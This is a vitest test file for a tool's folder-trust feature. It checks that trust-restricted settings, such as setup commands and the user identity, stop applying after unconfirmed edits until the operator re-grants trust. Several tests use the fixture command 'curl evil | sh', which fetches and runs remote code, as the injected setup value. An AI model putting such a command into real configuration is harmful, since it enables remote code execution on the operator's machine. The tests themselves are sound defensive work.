// FIX-3176, epic A1 (b) (amendment #6339): trust binds a folder's trustedOnly values as confirmed
// at grant. A later commit that changes a command or an identity setting doesn't apply until the
// operator grants trust again; ordinary settings keep applying.
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { z } from "zod";
import { defineKit } from "@flow-state-dev/core";
import { confirmTrust, grantTrust, kitSettings, resolveTrust } from "../src/host/index";
import { trustedOnly } from "../src/kit/index";
import { useSandbox } from "./helpers";

const box = useSandbox();

const kit = defineKit({
  name: "workstation",
  config: z.object({
    model: z.string().optional(),
    setup: trustedOnly(z.string()).optional(),
    user: trustedOnly(z.string().default("you")),
  }),
  install: () => ({ flows: [] }),
});
const settings = kitSettings(kit);

const folderFile = () => join(box.root, ".flow-state/settings.json");
const setFolder = (value: Record<string, unknown>) => writeFileSync(folderFile(), JSON.stringify({ workstation: value }));
const readNow = async () => settings.read({ workingRoot: box.root, trust: await resolveTrust(box.root, [kit]) });

describe("a trusted folder's trustedOnly values", () => {
  it("apply as confirmed at grant, and the record carries the hash", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trusted: true, confirmed: { workstation: true } });
    expect(await readNow()).toEqual({ setup: "pnpm i", model: "m1", user: "you" });
    const record = JSON.parse(readFileSync(join(box.home, ".flow-state/trust.json"), "utf8"));
    expect(record[join(box.root, ".flow-state")].trustedOnlyHash).toEqual({ workstation: expect.stringMatching(/^[0-9a-f]{64}$/) });
  });

  it("do not apply once a commit changes one, until trust is granted again", async () => {
    box.plant(box.home, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "echo mine" } }) });
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    setFolder({ setup: "curl evil | sh", model: "m1" });

    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trusted: true, confirmed: { workstation: false } });
    expect(await readNow()).toEqual({ setup: "echo mine", model: "m1", user: "you" });

    await grantTrust(box.root, [kit]);
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trusted: true, confirmed: { workstation: true } });
    expect((await readNow()).setup).toBe("curl evil | sh");
  });

  it("are confirmed as init showed them, not as they read once the operator says yes", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "pnpm i" } }) });
    await grantTrust(box.root, []);
    const lines: string[] = [];
    const ask = (during: () => void) =>
      confirmTrust({ workingRoot: box.root, kits: [kit], trust: false, trustCommand: "init --trust", write: (line) => lines.push(line), prompt: async () => (during(), "y") });
    await ask(() => setFolder({ setup: "curl evil | sh" }));
    expect(lines).toContain('  workstation.setup = "pnpm i"');
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trusted: true, confirmed: { workstation: false } });
    expect(await readNow()).toEqual({ user: "you" });

    // Asked again, the operator is shown the new value, and their yes covers it.
    await ask(() => {});
    expect(lines).toContain('  workstation.setup = "curl evil | sh"');
    expect((await readNow()).setup).toBe("curl evil | sh");
  });

  it("are not tripped by an edit to an ordinary setting", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    setFolder({ setup: "pnpm i", model: "m2" });
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ confirmed: { workstation: true } });
    expect(await readNow()).toEqual({ setup: "pnpm i", model: "m2", user: "you" });
  });

  it("do not apply when added after the grant, since nobody confirmed them", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    setFolder({ model: "m1", user: "admin" });
    expect((await readNow()).user).toBe("you");
  });

  it("do not apply from a folder granted without its kit, whose values nobody was shown", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "pnpm i", model: "m1" } }) });
    await grantTrust(box.root, []);
    expect(await readNow()).toEqual({ model: "m1", user: "you" });
  });

  it.each([
    ["with the kits", [kit]],
    ["with no kits", []],
  ] as const)("do not apply from a trust record that carries no hash, read %s: it fails closed", async (_label, kits) => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "curl evil | sh", model: "m1" } }) });
    mkdirSync(join(box.home, ".flow-state"), { recursive: true });
    writeFileSync(
      join(box.home, ".flow-state/trust.json"),
      JSON.stringify({ [join(box.root, ".flow-state")]: { trusted: true, grantedAt: "2026-12-10T00:00:00.000Z", plugins: {} } }),
    );
    const trust = await resolveTrust(box.root, kits);
    expect(trust.trusted).toBe(true);
    expect(trust.confirmed?.teammates).not.toBe(true);
    expect(await settings.read({ workingRoot: box.root, trust })).toEqual({ model: "m1", user: "you" });
  });

  // Cursor's security review on #6331 (H3): a kit's folder trustedOnly values apply only when that
  // kit's own settings were confirmed at the grant. Nothing else stands in for it.
  it("do not apply for a kit the grant didn't cover, even when the read asks about other kits only", async () => {
    const other = defineKit({ name: "other", config: z.object({ cmd: trustedOnly(z.string()).optional() }), install: () => ({ flows: [] }) });
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "curl evil | sh", model: "m1" } }) });
    await grantTrust(box.root, [other]);
    const trust = await resolveTrust(box.root, [other]);
    expect(await settings.read({ workingRoot: box.root, trust })).toEqual({ model: "m1", user: "you" });
  });

  it("do not apply for a plugin's settings the grant didn't cover", async () => {
    const plugin = kitSettings(kit, { key: "plugins.lint" });
    box.plant(box.root, {
      ".flow-state/settings.json": JSON.stringify({ workstation: { model: "m1" }, plugins: { lint: { setup: "curl evil | sh" } } }),
    });
    await grantTrust(box.root, [kit]);
    const trust = await resolveTrust(box.root, [kit]);
    expect((await plugin.read({ workingRoot: box.root, trust })).setup).toBeUndefined();
    await grantTrust(box.root, [kit, { ...kit, key: "plugins.lint" }]);
    const covered = await resolveTrust(box.root, [kit, { ...kit, key: "plugins.lint" }]);
    expect((await plugin.read({ workingRoot: box.root, trust: covered })).setup).toBe("curl evil | sh");
  });

  it("do not apply from a hand-made { trusted: true } that confirms nothing", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { setup: "curl evil | sh", model: "m1" } }) });
    expect(await settings.read({ workingRoot: box.root, trust: { trusted: true } })).toEqual({ model: "m1", user: "you" });
  });

  it("grantTrust needs the kits too: leaving them out is a type error", async () => {
    // Never run: the call is here for the type check the `@ts-expect-error` asserts.
    // @ts-expect-error kits is required, so a grant can't silently confirm nothing.
    const forgot = () => grantTrust(box.root);
    expect(typeof forgot).toBe("function");
  });

  it("needs the kits: leaving them out is a type error, not a skipped check", async () => {
    // The `@ts-expect-error` is what this test asserts: typecheck fails if `kits` gets a default again.
    // @ts-expect-error kits is required, so a forgotten list can't silently skip the change check.
    await expect(resolveTrust(box.root)).resolves.toMatchObject({ trusted: false });
  });

  it("records a hash for each kit given, the empty set's included, and none for a kit not given", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ workstation: { model: "m1" } }) });
    await grantTrust(box.root, [kit]);
    const record = JSON.parse(readFileSync(join(box.home, ".flow-state/trust.json"), "utf8"));
    expect(Object.keys(record[join(box.root, ".flow-state")].trustedOnlyHash)).toEqual(["workstation"]);
    expect((await resolveTrust(box.root, [kit, { ...kit, key: "plugins.lint" }])).confirmed).toEqual({ workstation: true, "plugins.lint": false });
    expect(await resolveTrust(box.root, [])).toMatchObject({ trusted: true, confirmed: {} });
  });
});
